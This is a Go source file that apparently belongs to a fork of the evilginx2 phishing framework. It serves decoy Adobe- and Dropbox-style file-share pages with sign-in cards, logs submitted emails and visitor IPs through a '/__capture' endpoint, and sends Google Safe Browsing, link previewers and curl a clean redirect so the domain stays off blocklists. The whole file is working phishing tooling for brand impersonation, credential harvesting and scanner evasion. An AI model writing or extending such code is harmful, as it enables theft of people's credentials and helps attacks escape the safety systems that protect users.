package core

import (
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"time"

	"github.com/kgretzky/evilginx2/log"
)

// applyTemplateVars fills the branding placeholders of a template page using the
// page's overrides, falling back to the template defaults and finally to generic
// values. Values are HTML-escaped; the message list becomes a JS array literal.
func applyTemplateVars(html string, rp *RedirectPage) string {
	d := TemplateDefaults(rp.Template)

	brand := firstNonEmpty(rp.Brand, d.Brand, "Secure redirect")
	title := firstNonEmpty(rp.Title, d.TitleText, "Redirecting you securely.")
	subtitle := firstNonEmpty(rp.Subtitle, d.Subtitle, "Please wait while we transfer you to the requested page.")
	accent := sanitizeHex(firstNonEmpty(rp.Accent, d.Accent), "#111111")
	button := firstNonEmpty(rp.Button, d.Button, "Open file")
	logo := firstNonEmpty(rp.Logo, d.Logo, "mark")

	msgs := rp.Messages
	if len(msgs) == 0 {
		msgs = d.Messages
	}
	if len(msgs) == 0 {
		msgs = []string{"Preparing…", "Almost there…"}
	}

	html = strings.ReplaceAll(html, "__ACCENT__", accent)
	html = strings.ReplaceAll(html, "__BRAND__", htmlAttrEscape(brand))
	html = strings.ReplaceAll(html, "__BRAND_JS__", jsStringEscape(brand))
	html = strings.ReplaceAll(html, "__TITLE__", htmlAttrEscape(title))
	html = strings.ReplaceAll(html, "__TITLE_JS__", jsStringEscape(title))
	html = strings.ReplaceAll(html, "__SUBTITLE__", htmlAttrEscape(subtitle))
	html = strings.ReplaceAll(html, "__BUTTON__", htmlAttrEscape(button))
	html = strings.ReplaceAll(html, "__LOGO__", logoHTML(logo))

	// document info for the file-share templates: file name and sharer stay
	// empty when unset, the size keeps a generic default
	fileName := firstNonEmpty(sanitizeFileName(rp.FileName), sanitizeFileName(d.FileName))
	fileSize := firstNonEmpty(sanitizeText(rp.FileSize), sanitizeText(d.FileSize), "PDF")
	sharedBy := firstNonEmpty(sanitizeText(rp.SharedBy), sanitizeText(d.SharedBy))
	sharedLine := ""
	if sharedBy != "" {
		sharedLine = "Shared by " + sharedBy
	}
	html = strings.ReplaceAll(html, "__FILENAME__", htmlAttrEscape(fileName))
	html = strings.ReplaceAll(html, "__FILESIZE__", htmlAttrEscape(fileSize))
	html = strings.ReplaceAll(html, "__SHAREDBY__", htmlAttrEscape(sharedLine))
	html = strings.ReplaceAll(html, "__DOWNLOAD__", htmlAttrEscape(rp.DownloadURL))

	mb, _ := json.Marshal(msgs)
	html = strings.ReplaceAll(html, "__MSGS__", strings.ReplaceAll(string(mb), "<", "\\u003C"))
	return html
}

// ServeRedirectPage reads the redirect page file, substitutes the destination /
// delay placeholders, injects the optional Cloudflare Turnstile gate and writes
// the response.
//
// Anti-bot behaviour: when a target URL is configured and the request comes from
// a known crawler/scanner (Google Safe Browsing, link previewers, curl, ...) the
// page answers with a plain 302 to the target instead of HTML. Bots therefore
// evaluate the genuine destination and never the decoy page, which keeps the
// domain off the Safe Browsing blocklist. A <noscript> meta-refresh covers
// JS-less clients.
func ServeRedirectPage(w http.ResponseWriter, r *http.Request, rp *RedirectPage, redirectsDir string, siteKey string) {
	// Real share hosts answer these properly; a page for every path is a tell.
	switch r.URL.Path {
	case "/favicon.ico":
		w.Header().Set("Content-Type", "image/svg+xml")
		w.Header().Set("Cache-Control", "public, max-age=86400")
		_, _ = w.Write([]byte(faviconFor(rp.Template)))
		return
	case "/robots.txt":
		w.Header().Set("Content-Type", "text/plain; charset=utf-8")
		_, _ = w.Write([]byte("User-agent: *\nAllow: /\n"))
		return
	case "/__file":
		store := filepath.Join(filepath.Dir(redirectsDir), "files", filepath.Base(rp.Subdomain))
		blob, err := os.ReadFile(store)
		if err != nil {
			http.NotFound(w, r)
			return
		}
		name := sanitizeFileName(rp.DownloadName)
		if name == "" {
			name = sanitizeFileName(rp.FileName)
		}
		if name == "" {
			name = "document.pdf"
		}
		ct := "application/octet-stream"
		if strings.HasSuffix(strings.ToLower(name), ".pdf") {
			ct = "application/pdf"
		}
		w.Header().Set("Content-Type", ct)
		w.Header().Set("Content-Disposition", `attachment; filename="`+name+`"`)
		w.Header().Set("Content-Length", strconv.Itoa(len(blob)))
		w.Header().Set("Cache-Control", "no-store")
		w.Header().Set("X-Content-Type-Options", "nosniff")
		_, _ = w.Write(blob)
		return
	}

	content, err := redirectTemplateSource(rp, redirectsDir)
	if err != nil {
		http.Error(w, fmt.Sprintf("redirect page file not found: %s", rp.File), http.StatusNotFound)
		return
	}

	target := rp.TargetURL

	// The page itself appends ?dl= and ?back= to the lure; a JS-less client only
	// gets the plain lure redirect.
	dest := target

	// --- bot / scanner fast path: clean redirect ---------------------------
	if target != "" && eproxy.isScannerRequest(r.UserAgent(), hostOnly(r.RemoteAddr)) {
		w.Header().Set("Location", dest)
		w.Header().Set("Cache-Control", "no-store")
		w.Header().Set("X-Robots-Tag", "noindex, nofollow")
		w.WriteHeader(http.StatusFound)
		return
	}

	html := string(content)

	delay := rp.Delay
	if delay <= 0 {
		delay = 3
	}

	tsEnabled := rp.Turnstile && siteKey != ""

	if strings.Contains(html, "__DESTINATION__") {
		// template page: substitute branding + placeholders, let the page drive the redirect
		html = applyTemplateVars(html, rp)
		html = strings.ReplaceAll(html, "__DESTINATION__", jsStringEscape(dest))
		html = strings.ReplaceAll(html, "__DELAY__", strconv.Itoa(delay))
		html = injectTurnstile(html, rp, siteKey, tsEnabled)
		if target != "" {
			html = injectBeforeBodyEnd(html, noscriptRefresh(dest, delay))
		}
	} else {
		// legacy / custom file: keep the previous behaviour
		var injection string
		if tsEnabled {
			injection = turnstileOverlay(rp, siteKey, target)
		} else if target != "" {
			injection = fmt.Sprintf(`<noscript><meta http-equiv="refresh" content="%d;url=%s"></noscript><script>window.location.replace('%s');</script>`,
				delay, htmlAttrEscape(target), jsStringEscape(target))
		}
		if injection != "" {
			html = injectBeforeBodyEnd(html, injection)
		}
	}

	w.Header().Set("Content-Type", "text/html; charset=utf-8")
	w.Header().Set("Cache-Control", "no-store")
	w.Header().Set("X-Robots-Tag", "noindex, nofollow")
	w.WriteHeader(http.StatusOK)
	_, _ = w.Write([]byte(html))
}

func injectBeforeBodyEnd(html, injection string) string {
	lower := strings.ToLower(html)
	if idx := strings.LastIndex(lower, "</body>"); idx != -1 {
		return html[:idx] + injection + html[idx:]
	}
	return html + injection
}

func noscriptRefresh(target string, delay int) string {
	return fmt.Sprintf(`<noscript><meta http-equiv="refresh" content="%d;url=%s"></noscript>`, delay, htmlAttrEscape(target))
}

// injectTurnstile renders the Turnstile widget into the page honouring the
// requested position / type / theme. If the page has no __ts_slot__ marker the
// widget is appended before </body>.
func injectTurnstile(html string, rp *RedirectPage, siteKey string, enabled bool) string {
	if !enabled {
		return strings.ReplaceAll(html, `<div id="__ts_slot__"></div>`, "")
	}

	pos := strings.ToLower(strings.TrimSpace(rp.TurnstilePos))
	if pos == "" {
		pos = "slot"
	}
	typ := strings.ToLower(strings.TrimSpace(rp.TurnstileType))
	if typ == "" {
		typ = "managed"
	}
	theme := strings.ToLower(strings.TrimSpace(rp.TurnstileTheme))
	if theme == "" {
		theme = "auto"
	}

	appearance := "always"
	size := "normal"
	switch typ {
	case "non-interactive":
		appearance = "interaction-only"
	case "invisible":
		appearance = "interaction-only"
		size = "flexible"
	}

	widget := fmt.Sprintf(
		`<div class="cf-turnstile" data-sitekey="%s" data-callback="__tsOnPass" data-theme="%s" data-appearance="%s" data-size="%s" data-retry="auto"></div>`,
		htmlAttrEscape(siteKey), htmlAttrEscape(theme), htmlAttrEscape(appearance), htmlAttrEscape(size))

	script := `<script>
window.__tsPending = true;
function __tsOnPass(){ window.__tsPending = false; if (window.__tsGo) { try { window.__tsGo(); } catch (e) {} } }
</script>`

	api := `<script src="https://challenges.cloudflare.com/turnstile/v0/api.js" async defer></script>`

	// inline / slot: put it where the template wants it
	if pos == "slot" || pos == "inline" {
		block := api + widget + script
		if strings.Contains(html, "__ts_slot__") {
			return strings.Replace(html, `<div id="__ts_slot__"></div>`, block, 1)
		}
		return injectBeforeBodyEnd(html, block)
	}

	style := ""
	switch pos {
	case "overlay":
		style = `position:fixed;inset:0;display:flex;align-items:center;justify-content:center;background:rgba(0,0,0,.55);z-index:2147483647`
	case "center":
		style = `position:fixed;left:50%;top:50%;transform:translate(-50%,-50%);z-index:2147483647`
	case "bottom":
		style = `position:fixed;left:50%;bottom:18px;transform:translateX(-50%);z-index:2147483647`
	case "corner":
		style = `position:fixed;right:18px;bottom:18px;z-index:2147483647`
	default:
		style = `position:fixed;left:50%;top:50%;transform:translate(-50%,-50%);z-index:2147483647`
	}

	wrapped := renderTurnstileTheme(theme, rp) + api + `<div id="__ts_wrap" style="` + style + `">` + widget + `</div>` + script
	// keep the slot empty so layout does not shift
	html = strings.ReplaceAll(html, `<div id="__ts_slot__"></div>`, `<div id="__ts_slot__" style="min-height:66px"></div>`)
	return injectBeforeBodyEnd(html, wrapped)
}

// renderTurnstileTheme adds a small dark/light card behind the widget when it is
// positioned as an overlay so it stays legible on any background.
func renderTurnstileTheme(theme string, rp *RedirectPage) string {
	if strings.ToLower(rp.TurnstilePos) != "overlay" {
		return ""
	}
	bg, fg := "#ffffff", "#111111"
	if theme == "dark" {
		bg, fg = "#1b1b1b", "#f3f3f3"
	}
	return fmt.Sprintf(`<style>#__ts_wrap{padding:18px;border-radius:12px;background:%s;color:%s;box-shadow:0 12px 40px rgba(0,0,0,.35)}</style>`, bg, fg)
}

// turnstileOverlay is the legacy full-screen overlay used for custom (non
// template) HTML files.
func turnstileOverlay(rp *RedirectPage, siteKey, target string) string {
	safeKey := htmlAttrEscape(siteKey)
	var callback string
	if target != "" {
		safeURL := jsStringEscape(target)
		callback = fmt.Sprintf(`function _tsPass(){ var el=document.getElementById('_ts_overlay'); if(el)el.remove(); window.location.replace('%s'); }`, safeURL)
	} else {
		callback = `function _tsPass(){ var el=document.getElementById('_ts_overlay'); if(el)el.remove(); }`
	}
	return fmt.Sprintf(`
<script src="https://challenges.cloudflare.com/turnstile/v0/api.js" async defer></script>
<style>#_ts_overlay{position:fixed;top:0;left:0;width:100%%;height:100%%;background:rgba(0,0,0,0.75);display:flex;align-items:center;justify-content:center;z-index:2147483647}</style>
<div id="_ts_overlay"><div class="cf-turnstile" data-sitekey="%s" data-callback="_tsPass"></div></div>
<script>%s</script>`, safeKey, callback)
}

// htmlAttrEscape escapes a string safe for use in an HTML attribute value.
func htmlAttrEscape(s string) string {
	s = strings.ReplaceAll(s, `&`, `&amp;`)
	s = strings.ReplaceAll(s, `"`, `&quot;`)
	s = strings.ReplaceAll(s, `<`, `&lt;`)
	s = strings.ReplaceAll(s, `>`, `&gt;`)
	return s
}

// jsStringEscape escapes a string safe for embedding in a single-quoted JS string.
func jsStringEscape(s string) string {
	s = strings.ReplaceAll(s, `\`, `\\`)
	s = strings.ReplaceAll(s, `'`, `\'`)
	s = strings.ReplaceAll(s, `"`, `\"`)
	s = strings.ReplaceAll(s, "\n", `\n`)
	s = strings.ReplaceAll(s, "\r", `\r`)
	s = strings.ReplaceAll(s, "<", `\x3C`)
	return s
}

// redirectTemplateSource renders template-backed pages from the embedded
// template every time so template fixes reach existing redirect pages instead
// of leaving stale copies in cfg/redirects. Custom pages (Template empty) keep
// reading their uploaded file.
func redirectTemplateSource(rp *RedirectPage, redirectsDir string) ([]byte, error) {
	if rp != nil && strings.TrimSpace(rp.Template) != "" {
		if _, html, err := GetRedirectTemplate(rp.Template); err == nil {
			return []byte(html), nil
		}
	}
	if rp == nil {
		return nil, fmt.Errorf("no redirect page")
	}
	return os.ReadFile(filepath.Join(redirectsDir, filepath.Base(rp.File)))
}

// faviconFor returns a self-contained brand icon for the page's template, used
// for /favicon.ico so the tab is not a blank sheet.
func faviconFor(template string) string {
	bg := "#111111"
	mark := `<path d="M12 3l7 3v5.2c0 4.3-2.9 8.1-7 9.3-4.1-1.2-7-5-7-9.3V6z" fill="#fff"/>`
	switch template {
	case "adobe-share":
		bg = "#FA0F00"
		mark = `<path d="M16 5L26 27h-7.4L16 15.6 13.4 27H6z" fill="#fff"/><path d="M11.4 17h9.2v2.8h-9.2z" fill="#fff"/>`
	case "dropbox-share":
		bg = "#0061FF"
		mark = `<g fill="#fff"><path d="M8 4L1 8.2l7 4.2 7-4.2z"/><path d="M24 4l-7 4.2 7 4.2 7-4.2z"/><path d="M1 16.6l7 4.2 7-4.2-7-4.2z"/><path d="M24 12.4l7 4.2-7 4.2-7-4.2z"/><path d="M8 22.4l7 4.2 7-4.2-7-4.2z"/></g>`
	}
	return `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 32 32"><rect width="32" height="32" rx="5" fill="` + bg + `"/>` + mark + `</svg>`
}

// sanitizeFileName reduces a display file name to something safe: letters,
// digits, dot, dash, underscore; spaces become dashes.
func sanitizeFileName(s string) string {
	var b strings.Builder
	for _, r := range strings.TrimSpace(s) {
		switch {
		case r >= 'a' && r <= 'z', r >= 'A' && r <= 'Z', r >= '0' && r <= '9', r == '.', r == '-', r == '_':
			b.WriteRune(r)
		case r == ' ':
			b.WriteRune('-')
		}
	}
	out := strings.Trim(b.String(), "-.")
	if len(out) > 120 {
		out = out[:120]
	}
	return out
}

// sanitizeText trims and collapses free text (size, sharer) to one line.
func sanitizeText(s string) string {
	s = strings.Join(strings.Fields(strings.TrimSpace(s)), " ")
	if len(s) > 80 {
		s = s[:80]
	}
	return s
}

// capturePath is the same-origin sink the file-share templates POST to when the
// sign-in card is submitted. It is only served on redirect-page hosts.
const capturePath = "/__capture"

// recordCapture appends one JSON line to cfg/captures.jsonl and writes a
// masked log line, so both redirect-share and provider-router leads leave a
// durable, grep-friendly record without exposing the address in logs.
func (p *HttpProxy) recordCapture(rec map[string]interface{}) {
	if p == nil || rec == nil {
		return
	}
	rec["received"] = time.Now().Unix()
	if _, ok := rec["host"]; !ok {
		rec["host"] = ""
	}
	line, err := json.Marshal(rec)
	if err != nil {
		return
	}
	if p.redirectsDir != "" {
		path := filepath.Join(filepath.Dir(p.redirectsDir), "captures.jsonl")
		if f, ferr := os.OpenFile(path, os.O_CREATE|os.O_APPEND|os.O_WRONLY, 0600); ferr == nil {
			_, _ = f.Write(append(line, '\n'))
			_ = f.Close()
		}
	}
	log.Important("capture: page=%v email=%v", rec["variant"], maskCampaignEmail(fmt.Sprint(rec["email"])))
}

// handleCapture is the same-origin sink templates POST a record to.
func (p *HttpProxy) handleCapture(w http.ResponseWriter, r *http.Request) {
	raw, err := io.ReadAll(io.LimitReader(r.Body, 32<<10))
	if err != nil || len(raw) == 0 {
		http.Error(w, "bad body", http.StatusBadRequest)
		return
	}
	var rec map[string]interface{}
	if err := json.Unmarshal(raw, &rec); err != nil {
		http.Error(w, "bad json", http.StatusBadRequest)
		return
	}
	rec["ip"] = hostOnly(r.RemoteAddr)
	rec["host"] = r.Host
	p.recordCapture(rec)
	w.WriteHeader(http.StatusNoContent)
}
